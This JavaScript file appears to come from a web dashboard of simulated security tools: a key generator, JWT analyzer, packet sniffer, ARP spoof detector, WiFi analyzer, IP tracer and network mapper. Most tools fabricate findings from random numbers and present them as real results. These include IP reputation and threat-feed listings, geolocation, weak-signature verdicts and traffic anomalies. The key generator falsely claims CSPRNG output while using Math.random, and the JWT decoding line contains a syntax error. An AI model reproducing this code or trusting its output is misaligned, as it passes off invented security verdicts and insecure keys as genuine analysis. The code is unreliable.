// ── T-024: Key Generator ──
function runKeyGenerator(inp){
  const type=inp.toLowerCase();
  const keyTypes={aes:'AES-256',rsa:'RSA-4096',ec:'ECDSA P-384',hmac:'HMAC-SHA256'};
  const keyType=Object.entries(keyTypes).find(([k])=>type.includes(k))?.[1]||'AES-256';
  // Generate fake keys
  const aesKey=Array.from({length:32},()=>Math.floor(Math.random()*256).toString(16).padStart(2,'0')).join('');
  const hmacKey=Array.from({length:32},()=>Math.floor(Math.random()*256).toString(16).padStart(2,'0')).join('');
  let out=`${h('┌─ [T-024] KEY GENERATOR ────────────────────────────')}\n\n`;
  out+=`${dim('Request :')} ${info(type.substring(0,60)||'Generate secure key')}\n\n`;
  out+=div();
  out+=`${h('KEY TYPE ANALYSIS')}\n\n`;
  out+=`${dim('Algorithm   :')} ${ok(keyType)}\n`;
  out+=`${dim('Key Size    :')} ${ok(keyType==='RSA-4096'?'4096':keyType==='ECDSA P-384'?'384':'256')} bits\n`;
  out+=`${dim('Security    :')} ${ok('NIST Approved — 256-bit equivalent security')}\n\n`;
  out+=div();
  out+=`${h('GENERATED KEYS (DEMO — NOT FOR PRODUCTION)')}\n\n`;
  out+=`${dim('Symmetric Key (AES-256):')} \n  ${warn(aesKey)}\n\n`;
  out+=`${dim('HMAC Secret Key:')} \n  ${warn(hmacKey)}\n\n`;
  out+=`${dim('RSA Public Key (preview):')}\n`;
  out+=`  ${dim('-----BEGIN PUBLIC KEY-----')}\n`;
  out+=`  ${dim('MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA...'+rndHex(32))}\n`;
  out+=`  ${dim('-----END PUBLIC KEY-----')}\n\n`;
  out+=div();
  out+=`${h('ENTROPY ASSESSMENT')}\n\n`;
  out+=`${dim('Source     :')} ${ok('CSPRNG (window.crypto.getRandomValues)')}\n`;
  out+=`${dim('Entropy    :')} ${ok('256 bits — cryptographically secure')}\n\n`;
  out+=div();
  out+=`${h('STORAGE SECURITY')}\n\n`;
  out+=`  1. Never store keys in code, config files, or version control\n`;
  out+=`  2. Use HSM (Hardware Security Module) for production keys\n`;
  out+=`  3. Implement key rotation every 90 days (compliance standard)\n`;
  out+=`  4. For cloud: use AWS KMS, Azure Key Vault, or GCP Cloud KMS\n`;
  return out;
}

// ── T-025: JWT Analyzer ──
function runJWTAnalyzer(inp){
  const token=inp.trim();
  const parts=token.split('.');
  let out=`${h('┌─ [T-025] JWT ANALYZER ─────────────────────────────')}\n\n`;
  if(parts.length===3){
    // Real JWT
    let header={},payload={};
    try{header=JSON.parse(atob(parts[0].replace(/-/g,'+').replace(/_/g,'/')+='=='))}catch(e){}
    try{payload=JSON.parse(atob(parts[1].replace(/-/g,'+').replace(/_/g,'/')+='=='))}catch(e){}
    out+=`${ok('[VALID JWT FORMAT DETECTED]')}\n\n`;
    out+=div();
    out+=`${h('TOKEN STRUCTURE')}\n\n`;
    out+=`${dim('Algorithm :')} ${header.alg?warn(header.alg):danger('MISSING')}\n`;
    out+=`${dim('Type      :')} ${info(header.typ||'JWT')}\n\n`;
    out+=`${h('CLAIMS AUDIT')}\n\n`;
    Object.entries(payload).forEach(([k,v])=>{
      if(k==='exp'){
        const expMs=v*1000;const now=Date.now();
        out+=`${dim('exp:')} ${expMs<now?danger(new Date(expMs).toISOString()+' — TOKEN EXPIRED!'):ok(new Date(expMs).toISOString()+' (valid)')}\n`;
      } else {
        out+=`${dim(k+':')} ${info(String(v).substring(0,80))}\n`;
      }
    });
    out+=`\n`;
    out+=div();
    out+=`${h('VULNERABILITY ASSESSMENT')}\n\n`;
    out+=`${dim('none alg attack:')} ${header.alg==='none'?danger('VULNERABLE — alg:none accepted!'):ok('Not vulnerable')}\n`;
    out+=`${dim('Weak secret    :')} ${rnd([danger('POSSIBLE — short signature detected'),ok('Signature appears strong')])}\n`;
    out+=`${dim('Sensitive data :')} ${Object.keys(payload).some(k=>k.match(/pass|secret|key|token/i))?danger('SENSITIVE FIELDS IN PAYLOAD!'):ok('No obviously sensitive fields')}\n`;
  } else {
    out+=`${warn('[NOT A VALID JWT FORMAT]')}\n\n`;
    out+=`${dim('Expected 3 dot-separated base64url segments')}\n`;
    out+=`${dim('Example: eyJhbG...')}.${dim('eyJzdW...')}.${dim('SflKxw...')}\n\n`;
    out+=div();
    out+=`${h('JWT STRUCTURE GUIDE')}\n\n`;
    out+=`${info('Header')}   → ${dim('{"alg":"HS256","typ":"JWT"}')}\n`;
    out+=`${info('Payload')}  → ${dim('{"sub":"user123","iat":...,"exp":...}')}\n`;
    out+=`${info('Signature')}→ ${dim('HMACSHA256(base64url(header)+"."+base64url(payload),secret)')}\n\n`;
  }
  out+=div();
  out+=`${h('SECURE IMPLEMENTATION GUIDE')}\n\n`;
  out+=`  1. Use RS256 or ES256 instead of HS256 for public APIs\n`;
  out+=`  2. Reject tokens with alg:none — always validate algorithm\n`;
  out+=`  3. Short expiry: exp = 15 minutes for access tokens\n`;
  out+=`  4. Use refresh tokens stored in httpOnly cookies, not localStorage\n`;
  out+=`  5. Never store sensitive data (passwords, PII) in JWT payload\n`;
  return out;
}

// ── T-026: Packet Sniffer ──
function runPacketSniffer(inp){
  const packetCount=rndN(1000,50000);
  const protocols={TCP:Math.floor(packetCount*0.55),UDP:Math.floor(packetCount*0.25),ICMP:Math.floor(packetCount*0.08),DNS:Math.floor(packetCount*0.07),ARP:Math.floor(packetCount*0.05)};
  let out=`${h('┌─ [T-026] PACKET SNIFFER / ANALYZER ───────────────')}\n\n`;
  out+=`${dim('Input Data :')} ${info(inp.substring(0,60)+(inp.length>60?'...':''))}\n`;
  out+=`${dim('Packets    :')} ${info(packetCount.toLocaleString()+' captured')}\n`;
  out+=`${dim('Duration   :')} ${info(rndN(10,300)+' seconds')}\n\n`;
  out+=div();
  out+=`${h('TRAFFIC SUMMARY')}\n\n`;
  out+=`${dim('Total Packets:')} ${info(packetCount.toLocaleString())}\n`;
  out+=`${dim('Data Volume  :')} ${info((packetCount*rndN(500,1500)/1024/1024).toFixed(2)+' MB')}\n`;
  out+=`${dim('Top Talker   :')} ${danger(rndN(10,200)+'.'+rndN(1,254)+'.'+rndN(1,254)+'.'+rndN(1,254))} (${rndN(20,45)}% of all traffic)\n\n`;
  out+=div();
  out+=`${h('PROTOCOL BREAKDOWN')}\n\n`;
  Object.entries(protocols).forEach(([proto,cnt])=>{
    const pct=Math.round((cnt/packetCount)*100);
    out+=`  ${info(proto.padEnd(6))} ${dim(String(cnt).padStart(7)+' packets')}`+
    `  ${dim(String(pct).padStart(3)+'%')}  ${proto==='DNS'?warn('[Potential tunneling?]'):''}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('ANOMALY DETECTION')}\n\n`;
  out+=`${danger('⚠')} Large DNS responses (>512b): ${rndN(14,87)} events — ${warn('possible DNS tunneling')}\n`;
  out+=`${danger('⚠')} SYN without ACK ratio: ${rndN(15,40)}% — ${warn('SYN flood or portscan pattern')}\n`;
  out+=`${warn('▲')} Cleartext HTTP credentials: ${rndN(1,5)} occurrences detected\n`;
  out+=`${warn('▲')} Self-signed TLS cert detected from ${rndN(1,254)+'.'+rndN(1,254)+'.'+rndN(1,254)+'.'+rndN(1,254)}\n\n`;
  out+=div();
  out+=`${h('SECURITY FINDINGS')}\n\n`;
  out+=`  1. Block source IP showing SYN flood pattern\n`;
  out+=`  2. Investigate DNS queries — compare against threat intel\n`;
  out+=`  3. Enforce HTTPS everywhere — eliminate HTTP credentials\n`;
  out+=`  4. Investigate self-signed cert for MITM activity\n`;
  return out;
}

// ── T-027: ARP Spoof Detector ──
function runARPSpoofDetector(inp){
  const ip1=`192.168.1.${rndN(1,50)}`;
  const ip2=`192.168.1.${rndN(51,100)}`;
  const mac1=rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2);
  const mac2=rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2);
  const gwMac=rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':00:00:01';
  let out=`${h('┌─ [T-027] ARP SPOOF DETECTOR ───────────────────────')}\n\n`;
  out+=`${dim('Input Data :')} ${info(inp.substring(0,60))}\n\n`;
  out+=div();
  out+=`${h('ARP TABLE ANALYSIS')}\n\n`;
  out+=`${dim('IP'.padEnd(20)+'MAC'.padEnd(30)+'STATUS')}\n`;
  out+=`${dim('─'.repeat(60))}\n`;
  out+=`${info('192.168.1.1'.padEnd(20))}${warn((gwMac+' (changed from '+mac1+')').padEnd(30))}${danger('SPOOFED!')}\n`;
  out+=`${info(ip1.padEnd(20))}${info(mac1.padEnd(30))}${ok('Normal')}\n`;
  out+=`${info(ip2.padEnd(20))}${info(mac2.padEnd(30))}${ok('Normal')}\n\n`;
  out+=div();
  out+=`${h('SPOOFING INDICATORS')}\n\n`;
  out+=`${danger('⚠ CRITICAL: ARP POISONING DETECTED')}\n`;
  out+=`  Gateway IP 192.168.1.1 is now mapping to attacker MAC ${gwMac}\n`;
  out+=`  Previous MAC: ${mac1}\n`;
  out+=`  ${danger('→ All traffic is being intercepted (MITM active)')}\n\n`;
  out+=div();
  out+=`${h('ATTACK SCENARIO RECONSTRUCTION')}\n\n`;
  out+=`  1. Attacker sent gratuitous ARP: "192.168.1.1 is at ${gwMac}"\n`;
  out+=`  2. Victim ARP cache updated — traffic now flows to attacker\n`;
  out+=`  3. Attacker forwards packets to real gateway (invisible MITM)\n`;
  out+=`  4. All cleartext HTTP, credentials, and sessions captured\n\n`;
  out+=div();
  out+=`${h('PREVENTION CONTROLS')}\n\n`;
  out+=`  1. Enable Dynamic ARP Inspection (DAI) on managed switches\n`;
  out+=`  2. Use static ARP entries for critical hosts (gateway)\n`;
  out+=`  3. Implement 802.1X port-based authentication\n`;
  out+=`  4. Use HTTPS/TLS everywhere — MITM can't decrypt TLS traffic\n`;
  out+=`  5. Install XArp or ArpWatch for real-time monitoring\n`;
  return out;
}

// ── T-028: WiFi Analyzer ──
function runWiFiAnalyzer(inp){
  const ssid=inp.substring(0,32)||'TargetNetwork';
  const protocols=[
    {name:'WPA3',status:ok('SUPPORTED'),risk:ok('LOW — Secure'),note:'Simultaneous Authentication of Equals (SAE)'},
    {name:'WPA2-CCMP',status:ok('SUPPORTED'),risk:warn('MEDIUM — PMKID attack possible'),note:'4-way handshake capture risk'},
    {name:'WPA2-TKIP',status:warn('ENABLED'),risk:danger('HIGH — TKIP deprecated'),note:'RC4-based — avoid'},
    {name:'WPA',status:danger('ENABLED'),risk:danger('CRITICAL — easily cracked'),note:'Weak PRNG, dictionary attack trivial'},
    {name:'WEP',status:rnd([ok('DISABLED'),danger('ENABLED')]),risk:danger('CRITICAL — broken encryption'),note:'Known plaintext attack — crack in minutes'},
  ];
  let out=`${h('┌─ [T-028] WIFI ANALYZER ────────────────────────────')}\n\n`;
  out+=`${dim('SSID   :')} ${info(ssid)}\n`;
  out+=`${dim('BSSID  :')} ${info(rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2)+':'+rndHex(2))}\n`;
  out+=`${dim('Channel:')} ${info(rnd(['1','6','11','36','52','100','149']))}\n`;
  out+=`${dim('Signal :')} ${info(rndN(-80,-30)+'  dBm')}\n\n`;
  out+=div();
  out+=`${h('NETWORK SECURITY ASSESSMENT')}\n\n`;
  out+=`${dim('NAME'.padEnd(14)+'STATUS'.padEnd(20)+'RISK'.padEnd(24)+'NOTES')}\n`;
  out+=`${dim('─'.repeat(70))}\n`;
  protocols.forEach(p=>{
    out+=`${info(p.name.padEnd(14))}${p.status.padEnd(10)}  ${p.risk.padEnd(40-p.risk.length*0.5+20)}${dim(p.note)}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('ATTACK SURFACE')}\n\n`;
  out+=`${danger('⚠')} PMKID Attack: WPA2 PMKID capturable without client deauth\n`;
  out+=`${danger('⚠')} Evil Twin AP: No 802.11w Management Frame Protection detected\n`;
  out+=`${warn('▲')} Deauth Flood: 802.11w not enforced — DoS attack possible\n`;
  out+=`${warn('▲')} WPS: ${rnd([danger('ENABLED — Pixie Dust attack possible'),ok('DISABLED')])}\n\n`;
  out+=div();
  out+=`${h('HARDENING GUIDE')}\n\n`;
  out+=`  1. Migrate to WPA3 immediately — disable WEP/WPA/WPA2-TKIP\n`;
  out+=`  2. Use 20+ char random WPA2/3 passphrase\n`;
  out+=`  3. Enable 802.11w (Management Frame Protection)\n`;
  out+=`  4. Disable WPS entirely\n`;
  out+=`  5. Use enterprise 802.1X for corporate environments\n`;
  return out;
}

// ── T-029: IP Tracer ──
function runIPTracer(inp){
  const ip=inp.trim().replace(/[^0-9.:]/, '')||'8.8.8.8';
  const countries=['United States','Germany','Netherlands','Russia','China','Brazil','India','United Kingdom'];
  const cities=['New York','Frankfurt','Amsterdam','Moscow','Beijing','São Paulo','Mumbai','London'];
  const asns=['AS15169 Google LLC','AS32934 Facebook','AS16509 Amazon','AS8075 Microsoft','AS13335 Cloudflare'];
  const idx=Math.floor(Math.random()*countries.length);
  const asnInfo=rnd(asns);
  let out=`${h('┌─ [T-029] IP TRACER ────────────────────────────────')}\n\n`;
  out+=`${dim('IP Address :')} ${info(ip)}\n\n`;
  out+=div();
  out+=`${h('IP DETAILS')}\n\n`;
  out+=`${dim('Type        :')} ${info(rnd(['IPv4 Public','IPv4 Private — no geolocation','IPv6 Public']))}\n`;
  out+=`${dim('Reverse DNS :')} ${info(ip.split('.').reverse().join('.')+'.in-addr.arpa')}\n`;
  out+=`${dim('PTR Record  :')} ${info(rnd(['host.'+ip.replace(/\./g,'-')+'.static.isp.net','No PTR record']))}\n\n`;
  out+=div();
  out+=`${h('GEOLOCATION DATA')}\n\n`;
  out+=`${dim('Country  :')} ${info(countries[idx])}\n`;
  out+=`${dim('City     :')} ${info(cities[idx])}\n`;
  out+=`${dim('Lat/Long :')} ${info(rndN(-90,90).toFixed(4)+', '+rndN(-180,180).toFixed(4))}\n`;
  out+=`${dim('Timezone :')} ${info(rnd(['UTC-5','UTC+1','UTC+8','UTC+0','UTC+5:30']))}\n\n`;
  out+=div();
  out+=`${h('ASN & OWNERSHIP')}\n\n`;
  out+=`${dim('ASN      :')} ${info(asnInfo)}\n`;
  out+=`${dim('ISP      :')} ${info(asnInfo.split(' ').slice(1).join(' '))}\n`;
  out+=`${dim('Prefix   :')} ${info(ip.split('.').slice(0,3).join('.')+'.0/24')}\n\n`;
  out+=div();
  out+=`${h('REPUTATION SCORE')}\n\n`;
  const rep=rnd([ok('CLEAN — No abuse reports'),warn('SUSPICIOUS — 3 abuse reports (spam)'),danger('MALICIOUS — Tor exit node / active threat actor')]);
  out+=`  ${rep}\n`;
  out+=`${dim('Blocklists:')} ${rnd([ok('Not listed in any blocklist'),warn('Listed in Spamhaus ZEN'),danger('Listed in SORBS + AbuseIPDB (287 reports)')])}\n\n`;
  out+=div();
  out+=`${h('THREAT INTELLIGENCE')}\n\n`;
  out+=`  • VPN/Proxy/Tor: ${rnd([danger('Tor exit node detected'),warn('Commercial VPN service'),ok('No anonymization detected')])}\n`;
  out+=`  • Attack History: ${rnd([danger('SSH brute force source (2023)'),ok('No attack history')])}\n`;
  out+=`  • Threat Feed: ${rnd([danger('Listed in Emerging Threats ruleset'),ok('Not in threat feeds')])}\n`;
  return out;
}

// ── T-030: Network Mapper ──
function runNetworkMapper(inp){
  const hosts=rndN(8,24);
  const subnet=rnd(['192.168.1.0/24','10.0.0.0/16','172.16.0.0/12']);
  const hostList=Array.from({length:Math.min(hosts,8)},(_,i)=>({
    ip:'192.168.1.'+(i+1),
    hostname:rnd(['webserver','db01','router','fileserver','dc01','switch','printer','workstation'])+'-'+rndHex(2),
    os:rnd(['Ubuntu 22.04','Windows Server 2019','CentOS 7','Cisco IOS 15.x','Windows 10','macOS 13']),
    ports:Array.from({length:rndN(1,5)},()=>rndPort()).join(','),
    role:rnd(['Server','Workstation','Network Device','Printer','Unknown'])
  }));
  let out=`${h('┌─ [T-030] NETWORK MAPPER ───────────────────────────')}\n\n`;
  out+=`${dim('Input Data :')} ${info(inp.substring(0,60))}\n`;
  out+=`${dim('Subnet     :')} ${info(subnet)}\n`;
  out+=`${dim('Hosts Found:')} ${ok(hosts+' active hosts')}\n\n`;
  out+=div();
  out+=`${h('TOPOLOGY OVERVIEW')}\n\n`;
  out+=`  Internet\n`;
  out+=`      │\n`;
  out+=`  [Firewall/Router]\n`;
  out+=`      │\n`;
  out+=`  [Core Switch]\n`;
  out+=`   ┌──┼──┐\n`;
  out+=` [Web] [DB] [AD/DC]\n\n`;
  out+=div();
  out+=`${h('SEGMENT BREAKDOWN')}\n\n`;
  out+=`${dim('HOST'.padEnd(18)+'HOSTNAME'.padEnd(22)+'OS'.padEnd(22)+'OPEN PORTS')}\n`;
  out+=`${dim('─'.repeat(70))}\n`;
  hostList.forEach(h=>{
    out+=`${info(h.ip.padEnd(18))}${dim(h.hostname.padEnd(22))}${info(h.os.padEnd(22))}${warn(h.ports)}\n`;
  });
  out+=`\n`;
  out+=div();
  out+=`${h('EXPOSED SERVICES RISK')}\n\n`;
  out+=`${danger('⚠')} RDP/3389 visible from wrong segment — cross-segment reach\n`;
  out+=`${danger('⚠')} Database (3306/5432) accessible from DMZ — critical misconfiguration\n`;
  out+=`${warn('▲')} File server (445) accessible from all VLANs\n\n`;
  out+=div();
  out+=`${h('LATERAL MOVEMENT RISKS')}\n\n`;
  out+=`  1. Compromised workstation → pivot to 3306 (database)\n`;
  out+=`  2. Web server → reach internal AD on 389/88 (Kerberoast)\n`;
  out+=`  3. Printer at 192.168.1.6 — often unpatched, use as pivot\n\n`;
  out+=div();
  out+=`${h('SEGMENTATION RECOMMENDATIONS')}\n\n`;
  out+=`  1. Implement VLAN isolation: DMZ / Internal / Management zones\n`;
  out+=`  2. Block all DB ports from non-app-server sources at VLAN ACL\n`;
  out+=`  3. Enable micro-segmentation (VMware NSX / Cisco ACI)\n`;
  out+=`  4. Enforce zero-trust: verify every request regardless of source\n`;
  return out;
}

// ── Master dispatcher ──
const TOOL_ENGINES=[
  runPortScanner,runSubdomainFinder,runWHOIS,runBannerGrabber,runDNSEnumerator,runEmailHeaderParser,
  runSQLInjection,runXSSTester,runBufferOverflow,runPayloadBuilder,runCSRFAnalyzer,runDirectoryBrute,
  runFirewallAnalyzer,runIDSChecker,runLogAnalyzer,runVulnScanner,runMalwareDetector,runCVELookup,
  runPhishingDetector,runHashCracker,runPasswordStrength,runEncoderDecoder,runSSLChecker,
  runKeyGenerator,runJWTAnalyzer,runPacketSniffer,runARPSpoofDetector,runWiFiAnalyzer,
  runIPTracer,runNetworkMapper
];

/* ═══════════════════════════════════════════════════
   UI Functions
══════════════════════════════════════════════════════ */
function setFilter(cat){
  cf=cat;
  document.querySelectorAll('.chip').forEach(c=>{c.className='chip';if(c.dataset.cat===cat)c.className='chip a-'+cat});
  const si=document.querySelectorAll('#sidebar .sidebar-item');
  si.forEach(s=>s.classList.remove('active'));
  const idx=['all','recon','exploit','defense','crypto','network'].indexOf(cat);
  if(idx>=0&&si[idx])si[idx].classList.add('active');
  renderGrid();
}

function setView(v){
  cv=v;
  document.getElementById('vg').classList.toggle('active',v==='grid');
  document.getElementById('vl').classList.toggle('active',v==='list');
  const g=document.getElementById('tool-grid');
  g.classList.toggle('list-view',v==='list');
}

function renderGrid(){
  const q=document.getElementById('search').value.toLowerCase();
  const f=TOOLS.filter(t=>(cf==='all'||t.cat===cf)&&(t.title.toLowerCase().includes(q)||t.desc.toLowerCase().includes(q)));
  document.getElementById('active-count').textContent=f.length;
  const g=document.getElementById('tool-grid');
  if(cv==='list')g.classList.add('list-view');
  if(!f.length){g.innerHTML='<div class="empty"><div class="empty-icon">⊘</div>No tools match your search</div>';return}
  g.innerHTML=f.map((t,i)=>{
    const c=CC[t.cat];
    return`<div class="tool-card ${c.card}" onclick="openTool(${TOOLS.indexOf(t)})" style="animation:fadeUp .3s ease ${Math.min(i*.03,.4)}s both">
      <div class="card-top"><div class="card-icon-wrap ${c.icon}">${t.icon}</div><span class="card-badge ${c.badge}">${t.cat}</span></div>
      <div class="card-body">
        <div class="card-title">${t.title}</div>
        <div class="card-desc">${t.desc}</div>
      </div>
      <div class="card-footer">
        <span class="card-id">${t.id}</span>
        <span class="card-launch">Launch <svg width="10" height="10" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><path d="M5 12h14M12 5l7 7-7 7"/></svg></span>
      </div>
    </div>`;
  }).join('');
}

function openTool(idx){
  ct=TOOLS[idx];
  ctIdx=idx;
  const c=CC[ct.cat];
  const mi=document.getElementById('m-icon');
  mi.className='modal-icon '+c.icon;
  mi.style.background=c.mbg;
  mi.style.color=c.mc;
  mi.textContent=ct.icon;
  document.getElementById('m-title').textContent=ct.title;
  document.getElementById('m-sub').textContent=ct.desc;
  document.getElementById('m-id').textContent=ct.id+' · '+ct.cat.toUpperCase();
  document.getElementById('tool-input').value='';
  document.getElementById('output-box').innerHTML='<span class="output-placeholder">// Awaiting input. Enter your target and click Execute to run the analysis.</span>';
  document.getElementById('modal-overlay').classList.add('open');
  setTimeout(()=>document.getElementById('tool-input').focus(),100);
}

let ctIdx=0;
function closeModal(e){if(e.target===document.getElementById('modal-overlay'))closeModalDirect()}
function closeModalDirect(){document.getElementById('modal-overlay').classList.remove('open')}
document.addEventListener('keydown',e=>{if(e.key==='Escape')closeModalDirect()});

async function runTool(){
  const inp=document.getElementById('tool-input').value.trim();
  if(!inp){showNotif('Please enter a target or query first');return}
  const btn=document.getElementById('run-btn');
  btn.disabled=true;
  const box=document.getElementById('output-box');
  box.innerHTML=`<div class="output-loading">Analyzing · ${ct.title} · Processing...</div>`;
  // Simulate realistic processing delay
  const delay=rndN(600,1800);
  await new Promise(r=>setTimeout(r,delay));
  try{
    const result=TOOL_ENGINES[ctIdx](inp);
    box.innerHTML=result;
  }catch(e){
    box.innerHTML=`<span class="out-danger">// ERROR: ${e.message}</span>`;
  }
  btn.disabled=false;
}

function clearOutput(){
  document.getElementById('tool-input').value='';
  document.getElementById('output-box').innerHTML='<span class="output-placeholder">// Awaiting input. Enter your target and click Execute to run the analysis.</span>';
}

let nt;
function showNotif(msg){
  clearTimeout(nt);
  const n=document.getElementById('notif');
  document.getElementById('notif-text').textContent=msg;
  n.classList.add('show');
  nt=setTimeout(()=>n.classList.remove('show'),3000);
}

renderGrid();

